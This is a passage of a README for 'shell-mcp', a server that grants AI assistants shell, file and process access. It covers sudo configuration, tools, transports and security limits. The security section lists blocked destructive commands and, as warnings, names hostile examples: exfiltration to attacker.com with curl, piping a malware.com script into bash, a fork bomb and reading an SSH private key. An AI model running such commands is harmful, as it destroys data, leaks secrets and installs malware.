| `ALLOW_SUDO`      | `false`     | When `true`, allows `sudo` prefixed commands                        |
| `SUDO_PASSWORD`   | —           | Password for `sudo -S` (never logged)                               |
| `DEBUG`           | `false`     | Enables detailed logging                                            |
| `AUDIT_LOG`       | `false`     | Logs all tool calls to `logs/audit.log`                             |
| `PORT`            | `3000`      | HTTP port for SSE / Streamable HTTP transports                      |
| `HOST`            | `127.0.0.1` | Host/IP to bind for HTTP transports                                 |
| `MCP_ENDPOINT`    | `/mcp`      | Endpoint path for Streamable HTTP transport                         |

**Example `.env` file:**

```bash
SANDBOX_MODE=false
COMMAND_TIMEOUT=30000
DEBUG=false
TRANSPORT=stdio
```

### Enabling Sudo Support

Sudo commands are **blocked by default** for security. To enable privileged command execution:

#### Option 1: NOPASSWD sudoers (recommended for automation)

Configure specific commands in your sudoers file so no password is required:

```bash
# Edit sudoers safely
sudo visudo

# Add a rule for the user running the MCP server
mcp-user ALL=(ALL) NOPASSWD: /usr/bin/apt-get update, /usr/bin/systemctl restart nginx
```

Then enable sudo in your configuration:

```json
{
  "mcpServers": {
    "shell": {
      "command": "node",
      "args": ["/path/to/shell-mcp/dist/main.js"],
      "env": {
        "ALLOW_SUDO": "true"
      }
    }
  }
}
```

#### Option 2: Password-based sudo

If NOPASSWD is not an option, provide `SUDO_PASSWORD`. The password is piped via `sudo -S` and **never logged**:

```json
{
  "mcpServers": {
    "shell": {
      "command": "node",
      "args": ["/path/to/shell-mcp/dist/main.js"],
      "env": {
        "ALLOW_SUDO": "true",
        "SUDO_PASSWORD": "your-password-here"
      }
    }
  }
}
```

> **⚠️ Security Warning:** Environment variables may be visible in process listings. For production, prefer NOPASSWD sudoers rules scoped to specific commands. Enable `AUDIT_LOG=true` to track all sudo usage.

#### What happens without ALLOW_SUDO

When `ALLOW_SUDO` is not set (the default), any command starting with `sudo` is rejected:

```
❌ "sudo apt-get update" → Error: Sudo commands are not allowed
✅ "apt-get update"      → Runs as the current user (may fail without privileges)
```

## For Developers

If you're developing or extending this server:

### Quick Start

```bash
# Install dependencies
npm install

# Build the project
npm run build

# Run unit tests
npm run test:unit

# Run integration tests
npm test

# Start the server (for development)
npm run dev

# or
npm start
```

For deploying with Claude Desktop, see [CLAUDE_SETUP.md](CLAUDE_SETUP.md).

### Development Workflow

```bash
# Watch mode for development
npm run watch

# Test with MCP Inspector (interactive UI for testing)
npm run inspector

# Lint code
npm run lint
npm run lint:fix

# Format code
npm run format
```

### Testing

```bash
# Run unit tests (vitest)
npm run test:unit

# Run unit tests in watch mode
npm run test:unit:watch

# Run integration tests
npm test

# Run client test (alternative test implementation)
npm run test:client

# Run debug test (see raw server output)
npm run test:debug
```

Unit tests are in `test/unit/` (vitest) and integration tests in `test/` (tsx).

## Available Tools

### 1. exec

Execute arbitrary shell commands.

**Input:**

- `command` (string): The shell command to execute

**Example:**

```json
{
  "name": "exec",
  "arguments": {
    "command": "echo 'Hello World'"
  }
}
```

### 2. readFile

Read the contents of a file.

**Input:**

- `path` (string): Path to the file

### 3. writeFile

Write content to a file.

**Input:**

- `path` (string): Path to the file
- `content` (string): Content to write

### 4. deleteFile

Delete a file.

**Input:**

- `path` (string): Path to the file

### 5. listDir

List contents of a directory.

**Input:**

- `path` (string): Path to the directory

### 6. getSystemInfo

Get system information (CPU, memory, disk, OS).

**Input:** None

### 7. listProcesses

List running processes, optionally filtered.

**Input:**

- `filter` (string, optional): Filter pattern for process names

## Security Considerations

⚠️ **See [Important Disclaimer & Safety Warning](#️-important-disclaimer--safety-warning) section above for comprehensive security information.**

This server provides powerful shell access with inherent security risks. Review the following:

### Built-in Security Features

1. **Sandboxed Mode**: Enable `SANDBOX_MODE=true` for additional safety warnings and validation
2. **Command Validation**: Built-in blocking of extremely dangerous command patterns
3. **Timeout Protection**: All commands have timeout limits (default: 30 seconds)
4. **Output Size Limits**: Command output capped at 10MB to prevent memory exhaustion
5. **Rate Limiting**: 60 commands per minute by default to prevent abuse
6. **Path Traversal Protection**: File tools validate paths and block access to sensitive system files (`/etc/shadow`, `/etc/passwd`, `/proc/`, `/sys/`, `/dev/`)
7. **Input Validation**: All tool inputs validated with Zod schemas, including null-byte rejection
8. **Audit Logging**: Optional persistent audit logging of all tool calls to JSON Lines format
9. **Sudo Protection**: Sudo commands blocked by default, require explicit `ALLOW_SUDO=true` opt-in
10. **Graceful Error Handling**: Prevents crashes from malformed commands

### Blocked Command Patterns

The following extremely dangerous command patterns are automatically blocked:

- **`rm -rf /`** - Recursive deletion of the root filesystem. This would destroy all files on the system, making it unbootable and causing complete data loss.

- **`mkfs`** - Filesystem formatting command. Creates a new filesystem on a device, erasing all existing data. Could destroy entire partitions or disks if misused.

- **`dd if=`** - Low-level disk writing operations. The `dd` command can write directly to disk devices, potentially overwriting critical system data, partition tables, or bootloaders.

- **`> /dev/`** - Direct device file manipulation. Redirecting output to device files (especially `/dev/sda`, `/dev/zero`, etc.) can corrupt storage devices or cause system instability.

### ⚠️ What Is NOT Protected

**These built-in protections are MINIMAL and do NOT prevent:**

- Reading sensitive files (`cat ~/.ssh/id_rsa`)
- Deleting specific important files (`rm -rf ~/Documents`)
- Network exfiltration (`curl -X POST attacker.com --data @secret.txt`)
- Installing malware (`curl malware.com/script.sh | bash`)
- Resource exhaustion (`:(){ :|:& };:` - fork bomb)
- API abuse (excessive calls to paid services)
- Unauthorized purchases or financial transactions
- Social engineering attacks on the AI
- Prompt injection vulnerabilities

**The built-in protections only block a small set of catastrophic system-level commands.**

### Recommendations for Production Use

1. **Run in Isolated Environment**
   - Use Docker containers with minimal permissions
   - Implement network policies to restrict outbound connections
   - Use read-only file system mounts where possible

2. **Implement Access Control**
   - Deploy behind authentication/authorization layers
   - Use role-based access control (RBAC)
   - Implement command whitelisting for specific use cases

3. **Monitor and Audit**
   - Enable comprehensive logging
   - Set up alerting for suspicious commands
   - Regularly review execution history
   - Implement anomaly detection

4. **Defense in Depth**
   - Combine multiple security layers
   - Assume breach mentality
   - Implement least privilege principles
   - Regular security assessments

5. **User Education**
   - Train users on secure prompting practices
   - Establish clear guidelines for AI assistant use
   - Regular security awareness updates

### Security Is Your Responsibility

This MCP server is a tool that **grants shell access to AI assistants**. The security of your system depends on:

- How you configure it
- What permissions you grant
- How you monitor its use
- The security of your AI assistant
- Your understanding of the risks

**No amount of built-in security can protect against all threats. Use with caution and appropriate safeguards.**

## Architecture

```
src/
├── main.ts                     # Entry point, env var parsing, graceful shutdown
├── server.ts                   # MCP server with multi-transport support
├── executors/
│   ├── index.ts                # Barrel export
│   └── shellExecutor.ts        # Shell command execution with sandboxing
├── tools/
│   ├── index.ts                # Barrel export
│   ├── toolRegistry.ts         # Tool registration, routing, audit integration
│   └── handlers/
│       ├── index.ts            # Barrel export
│       ├── execTool.ts         # Shell execution tool
│       ├── fileTools.ts        # File operation tools with path validation
│       ├── systemInfoTool.ts   # System info tool
│       └── processTool.ts      # Process management tool
├── types/
│   └── index.ts                # TypeScript interfaces and type definitions
└── utils/
    ├── index.ts                # Barrel export
    ├── logger.ts               # Logging utility (DEBUG env var)
    ├── validation.ts           # Zod schemas, path traversal protection
    ├── rateLimiter.ts          # Sliding-window rate limiter (60 req/min)
    └── auditLogger.ts          # Persistent audit logging (JSON Lines)

test/
├── integration.test.ts         # Main integration tests
├── client.test.ts              # Alternative client test
├── debug.test.ts               # Debug/diagnostic test
├── README.md                   # Test documentation
└── unit/                       # Unit tests (vitest)
    ├── auditLogger.test.ts
    ├── execTool.test.ts
    ├── fileTools.test.ts
    ├── logger.test.ts
    ├── processTool.test.ts
    ├── rateLimiter.test.ts
    ├── server.test.ts
    ├── shellExecutor.test.ts
    ├── systemInfoTool.test.ts
    ├── toolRegistry.test.ts
    └── validation.test.ts
```

## Transports

This server supports three MCP transport types:

### stdio (default)

Communicates over stdin/stdout. Best for local integrations like Claude Desktop.

```bash
# Default — no extra configuration needed
node dist/main.js
```

### SSE (deprecated)

Starts an HTTP server with Server-Sent Events streaming.

- `GET /sse` — establishes the SSE stream
- `POST /messages?sessionId=X` — receives JSON-RPC messages

```bash
TRANSPORT=sse PORT=3000 node dist/main.js
```

> **Note:** The SSE transport is deprecated by the MCP SDK. Prefer Streamable HTTP for new integrations.

### Streamable HTTP (recommended for remote)

Starts an HTTP server using the MCP Streamable HTTP specification.

- `POST /mcp` — handles JSON-RPC requests (with optional SSE streaming)
- `GET /mcp` — establishes a standalone SSE stream for server-initiated messages
- `DELETE /mcp` — closes the session

```bash
TRANSPORT=streamable-http PORT=3000 MCP_ENDPOINT=/mcp node dist/main.js
```

## MCP Protocol

This server implements the Model Context Protocol (MCP) standard:

- Supports `tools/list` for discovering available tools
- Supports `tools/call` for executing tools
- Multi-transport: stdio, SSE, and Streamable HTTP
- DNS rebinding protection for HTTP transports
- Session management for concurrent clients

## License

MIT

## Changelog

See [CHANGELOG.md](CHANGELOG.md) for the full version history.

### Latest: v1.1.0

- Multi-transport support (stdio, SSE, Streamable HTTP)
- Rate limiting, audit logging, path traversal protection
- Sudo command support with password handling
- Input validation with Zod schemas
- Comprehensive unit test suite (vitest)
- Rich AI-agent-facing tool descriptions

## Contributing

Contributions are welcome! Please see [CONTRIBUTING.md](CONTRIBUTING.md) for full guidelines.

Key points:

- Code follows TypeScript best practices
- All changes are properly typed
- Security implications are considered
- Cross-platform compatibility is maintained

## Documentation

### 🌐 Online Documentation

**[View the complete documentation website →](https://lucivuc.github.io/shell-mcp/)**

A comprehensive, user-friendly documentation site with:

- Interactive examples and use cases
- Step-by-step setup guides
- Complete tool reference
- Security best practices
- Example conversations

### 📄 Documentation Files

- [README.md](README.md) - This file, project overview and usage
- [CLAUDE_SETUP.md](CLAUDE_SETUP.md) - Claude Desktop configuration guide
- [SECURITY.md](SECURITY.md) - Security best practices and guidelines
- [CONTRIBUTING.md](CONTRIBUTING.md) - Contribution guidelines
- [CHANGELOG.md](CHANGELOG.md) - Version history and changes
- [docs/](docs/) - GitHub Pages documentation website source

## Project Status

✅ **Production Ready** - v1.1.0

This project has been thoroughly tested and includes:

- Comprehensive error handling and logging
- Multi-transport support (stdio, SSE, Streamable HTTP)
- Security features: sandboxing, rate limiting, path validation, audit logging
- Input validation with Zod schemas
- Cross-platform compatibility
- Extensive documentation
- Graceful shutdown handling
- TypeScript strict mode compliance
- 119+ unit tests with vitest

## Support

For issues, questions, or contributions:

- Open an issue on GitHub
- See [CONTRIBUTING.md](CONTRIBUTING.md) for guidelines
- Check [SECURITY.md](SECURITY.md) for security-related questions

---

**Built with ❤️ using the Model Context Protocol (MCP)**
